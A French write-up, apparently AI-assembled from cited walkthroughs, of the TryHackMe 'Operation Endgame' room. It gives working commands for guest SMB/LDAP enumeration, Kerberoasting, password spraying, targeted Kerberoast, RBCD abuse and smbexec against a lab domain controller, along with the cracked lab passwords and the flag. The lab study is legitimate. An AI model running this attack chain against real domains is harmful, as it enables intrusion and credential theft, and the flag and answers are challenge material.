# TryHackMe - Operation Endgame - Write-up

## Informations générales

- **Plateforme** : TryHackMe [page:3]
- **Room** : [Operation Endgame](https://tryhackme.com/room/operationendgame) [page:3]
- **Difficulté** : Hard [page:3]
- **Thème** : exploitation complète d'un environnement **Active Directory** [page:1][page:2][page:3]
- **Objectif** : partir de zéro crédential et compromettre le domaine jusqu'à la récupération du flag final. [page:2][page:3]
- **Durée affichée par TryHackMe** : 60 min [page:3]

## Vue d'ensemble

Cette room enchaîne plusieurs techniques d'attaque AD dans une chaîne réaliste : identification du contrôleur de domaine, accès invité, énumération SMB/LDAP, Kerberoasting, password spraying, abus de permissions Active Directory, RDP, découverte de credentials dans un script et exécution finale en tant qu'administrateur du domaine. [web:37][page:1][page:2]

Le domaine ciblé est `thm.local` et le contrôleur de domaine s'appelle `AD` avec le FQDN `ad.thm.local`. Les services exposés incluent notamment DNS, Kerberos, LDAP, SMB et RDP, ce qui confirme immédiatement une cible de type Domain Controller. [page:1][page:2]

## Étape 1 - Enumération initiale

### Scan Nmap

```bash
nmap -T4 -n -sC -sV -Pn -p- TARGET_IP
```

Les ports relevés dans les walkthroughs incluent 53, 80, 88, 135, 139, 389, 443, 445, 464, 593, 636, 3268, 3269 et 3389. Cet ensemble est typique d'un **contrôleur de domaine Windows** avec LDAP, Kerberos, SMB et RDP actifs. [page:1][page:2]

### Ajout dans `/etc/hosts`

```bash
echo "TARGET_IP ad.thm.local thm.local" | sudo tee -a /etc/hosts
```

Les sources indiquent explicitement que le domaine est `thm.local` et l'hôte `ad.thm.local`, ce qui simplifie l'usage d'outils comme NetExec, BloodHound et Impacket. [page:1][page:2]

## Étape 2 - Guest access et énumération SMB/LDAP

Le point d'entrée principal est le compte **guest** sans mot de passe, qui peut s'authentifier à la fois sur SMB et LDAP. Cette configuration permet déjà d'énumérer des partages, des utilisateurs et même de demander certains tickets Kerberos. [page:1][page:2]

### Vérification SMB

```bash
nxc smb ad.thm.local -u 'guest' -p '' --shares
```

Les partages visibles incluent `IPC$`, `NETLOGON` et `SYSVOL`, et l'accès en lecture à `IPC$` est particulièrement intéressant pour l'énumération initiale. Le walkthrough jaxafed confirme aussi que l'authentification SMB invitée réussit directement. [page:1][page:2]

### Vérification LDAP

```bash
nxc ldap ad.thm.local -u 'guest' -p ''
```

L'authentification LDAP avec `guest` fonctionne également, ce qui ouvre la voie au Kerberoasting ou à d'autres formes d'énumération du domaine. C'est une faiblesse très forte, car un compte invité ne devrait jamais offrir ce niveau de visibilité. [page:1][page:2]

## Étape 3 - Kerberoasting de CODY_ROY

L'utilisateur `guest` peut demander des tickets de service pour des comptes ayant un SPN. Les sources identifient `CODY_ROY` comme compte **Kerberoastable** et montrent l'extraction d'un hash `krb5tgs`. [page:1][page:2]

### Extraction du TGS

```bash
nxc ldap ad.thm.local -u 'guest' -p '' --kerberoasting kerberoastables.txt
```

### Crack du hash

```bash
john kerberoastables.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Le mot de passe cracké pour `CODY_ROY` est `MKO)mko0`. Les deux walkthroughs convergent sur cette valeur et l'utilisent ensuite pour poursuivre l'attaque. [page:1][page:2]

### Validation des creds

```bash
nxc smb ad.thm.local -u 'CODY_ROY' -p 'MKO)mko0' --shares
```

## Étape 4 - BloodHound et cartographie des permissions

Avec les identifiants de `CODY_ROY`, il devient possible de collecter les données AD dans BloodHound afin d'identifier le chemin d'escalade. Les sources indiquent que cette étape met en évidence des relations utiles entre `ZACHARY_HUNT`, `JERRI_LANCASTER` et d'autres objets AD. [page:1][page:2]

### Collecte BloodHound

```bash
bloodhound-ce-python -u 'cody_roy@thm.local' -p 'MKO)mko0' --zip -dc ad.thm.local -c All -d thm.local -ns TARGET_IP --dns-timeout 10 --dns-tcp
```

L'un des constats majeurs est que `ZACHARY_HUNT` possède un droit **GenericWrite** sur `JERRI_LANCASTER`. Cette permission servira à lancer un **targeted Kerberoast** sur ce compte. [page:1][page:2]

## Étape 5 - Password spraying vers ZACHARY_HUNT

Une fois un premier mot de passe cracké, la room exploite la réutilisation de mots de passe dans le domaine. Après avoir récupéré la liste des utilisateurs, le mot de passe de `CODY_ROY` est testé sur d'autres comptes. [page:1][page:2]

### Enumération des users

```bash
nxc ldap ad.thm.local -u 'cody_roy' -p 'MKO)mko0' --users
```

### Password spray

```bash
nxc smb ad.thm.local -u users.txt -p 'MKO)mko0' --continue-on-success
```

Le compte `ZACHARY_HUNT` réutilise le même mot de passe `MKO)mko0`. Cette étape illustre parfaitement le danger du **password reuse** dans un environnement Active Directory. [page:1][page:2]

## Étape 6 - Targeted Kerberoast sur JERRI_LANCASTER

Comme `ZACHARY_HUNT` a **GenericWrite** sur `JERRI_LANCASTER`, il est possible d'ajouter temporairement un SPN sur cet utilisateur puis de demander un ticket de service pour le casser hors ligne. C'est la technique dite de **targeted Kerberoasting**. [web:37][page:1][page:2]

### Exploitation

```bash
python3 targetedKerberoast.py -v -d 'thm.local' -u 'ZACHARY_HUNT' -p 'MKO)mko0' --dc-host ad.thm.local --request-user JERRI_LANCASTER
```

### Crack du hash

```bash
john jerri_lancaster.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Le mot de passe cracké pour `JERRI_LANCASTER` est `lovinlife!`. Les sources concordent sur ce compte intermédiaire donnant ensuite accès au RDP. [page:1][page:2]

## Étape 7 - RDP avec JERRI_LANCASTER

Le compte `JERRI_LANCASTER` appartient au groupe **Remote Desktop Users**, ce qui permet une connexion interactive sur la machine. Même si le profil semble limité ou mal chargé, il reste possible d'ouvrir un shell avec `Win + R` puis `cmd`. [page:1][page:2]

### Connexion RDP

```bash
xfreerdp /v:ad.thm.local /u:'jerri_lancaster' /p:'lovinlife!' /dynamic-resolution /clipboard /cert:ignore
```

Une fois connecté, l'énumération locale fait apparaître le dossier `C:\Scripts`. Dans ce répertoire, le fichier `syncer.ps1` contient des identifiants en clair pour un autre utilisateur privilégié. [page:1][page:2]

## Étape 8 - Découverte des credentials de SANFORD_DAUGHERTY

La lecture de `C:\Scripts\syncer.ps1` révèle des identifiants valides pour `SANFORD_DAUGHERTY`. Le walkthrough Medium donne le mot de passe `RESET_ASAP123`, tandis que l'autre source masque partiellement la valeur mais confirme qu'il s'agit bien de ce compte et qu'il ouvre la voie à la compromission finale. [page:1][page:2]

### Lecture du script

```cmd
dir C:\Scripts
type C:\Scripts\syncer.ps1
```

### Validation

```bash
nxc smb ad.thm.local -u 'sanford_daugherty' -p 'RESET_ASAP123'
```

La sortie `Pwn3d!` indique que ce compte est administrateur local sur la cible, et BloodHound le présente aussi comme **Domain Admin**. C'est la dernière étape avant la récupération du flag. [page:1][page:2]

## Étape 9 - Shell SYSTEM et récupération du flag

Avec les identifiants de `SANFORD_DAUGHERTY`, l'exploitation finale peut se faire via `smbexec.py` afin d'obtenir un shell élevé sur le contrôleur de domaine. Les sources montrent un shell `nt authority\system` puis la lecture du flag dans le bureau de l'administrateur. [page:1][page:2]

### Exécution distante

```bash
smbexec.py 'THM.LOCAL/SANFORD_DAUGHERTY:RESET_ASAP123@ad.thm.local'
```

### Vérification et lecture du flag

```cmd
whoami
type C:\Users\Administrator\Desktop\flag.txt.txt
```

Le flag final affiché dans un des walkthroughs est `THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}`. L'autre source en masque une partie mais confirme que le flag est lu depuis le bureau d'`Administrator`. [page:1][page:2]

## Chemin d'attaque résumé

| Étape | Action | Résultat |
|---|---|---|
| 1 | Nmap / enum réseau | Identification du DC `ad.thm.local` / `thm.local` [page:1][page:2] |
| 2 | SMB/LDAP guest | Accès invité valide [page:1][page:2] |
| 3 | Kerberoasting | Hash de `CODY_ROY` cracké en `MKO)mko0` [page:1][page:2] |
| 4 | BloodHound | Découverte du chemin `ZACHARY_HUNT` → `JERRI_LANCASTER` [page:1][page:2] |
| 5 | Password spraying | `ZACHARY_HUNT` réutilise `MKO)mko0` [page:1][page:2] |
| 6 | Targeted Kerberoast | `JERRI_LANCASTER` cracké en `lovinlife!` [page:1][page:2] |
| 7 | RDP | Accès interactif avec `JERRI_LANCASTER` [page:1][page:2] |
| 8 | Script PowerShell | Découverte des creds `SANFORD_DAUGHERTY` [page:1][page:2] |
| 9 | smbexec | Shell SYSTEM + flag final [page:1][page:2] |

## Variante non intended - RBCD

Un des walkthroughs montre aussi un chemin non prévu par la room via **Resource-Based Constrained Delegation (RBCD)**. D'après BloodHound, le compte `guest` possède même un **GenericWrite** sur le contrôleur de domaine, ce qui permettrait de modifier `msDS-AllowedToActOnBehalfOfOtherIdentity` et d'abuser de `CODY_ROY` pour usurper `Administrator`. [page:1]

### Exemple de commande RBCD

```bash
rbcd.py THM.LOCAL/guest -no-pass -dc-ip TARGET_IP -delegate-to AD$ -delegate-from CODY_ROY -action write
getST.py -impersonate "Administrator" -spn "cifs/ad.thm.local" -k -no-pass 'THM.LOCAL/CODY_ROY:MKO)mko0'
KRB5CCNAME=Administrator@cifs_ad.thm.local@THM.LOCAL.ccache smbexec.py -k -no-pass Administrator@ad.thm.local
```

Cette voie montre à quel point les ACL AD mal configurées peuvent rendre un domaine totalement compromise, parfois même sans passer par tout le chemin intended. Pour tes notes pentest, c'est une excellente illustration d'abus combiné entre ACL, Kerberos et délégation. [page:1]

## Ce qu'il faut retenir

Cette room est une très bonne synthèse de plusieurs techniques AD essentielles : **Kerberoasting**, **password spraying**, **BloodHound**, **GenericWrite abuse**, **RDP pivot**, fuite de credentials en script et **commande distante via Impacket**. Elle montre surtout qu'une petite faiblesse initiale, ici un accès invité, peut suffire à compromettre tout un domaine si les erreurs de configuration s'enchaînent. [web:37][page:1][page:2]

Pour ton profil orienté pentest AD, les notions à bien mémoriser sont l'impact d'un accès `guest`, la chasse aux SPN, la réutilisation de mots de passe, l'analyse BloodHound des permissions DACL, ainsi que la recherche de secrets dans les scripts d'automatisation. C'est typiquement le genre de chaîne que tu peux réexploiter dans des labs plus réalistes ou dans tes rendus RNCP. [page:1][page:2]

## Notes Obsidian

- **Tags** : `#TryHackMe` `#ActiveDirectory` `#AD` `#Kerberoasting` `#BloodHound` `#PasswordSpraying` `#RBCD` `#Windows` `#Pentest`
- **Compétences travaillées** : enum réseau, enum SMB/LDAP, Kerberos attacks, password spraying, abus de DACL, RDP, post-exploitation Windows, Impacket. [page:1][page:2]
- **Outils utilisés** : `nmap`, `netexec`, `john`, `bloodhound-ce-python`, `targetedKerberoast.py`, `xfreerdp`, `smbexec.py`, `rbcd.py`, `getST.py`. [page:1][page:2]
- **À revoir** : SPN, TGS, GenericWrite, ACL AD, delegation, RBCD, secrets dans scripts PowerShell. [page:1][page:2]
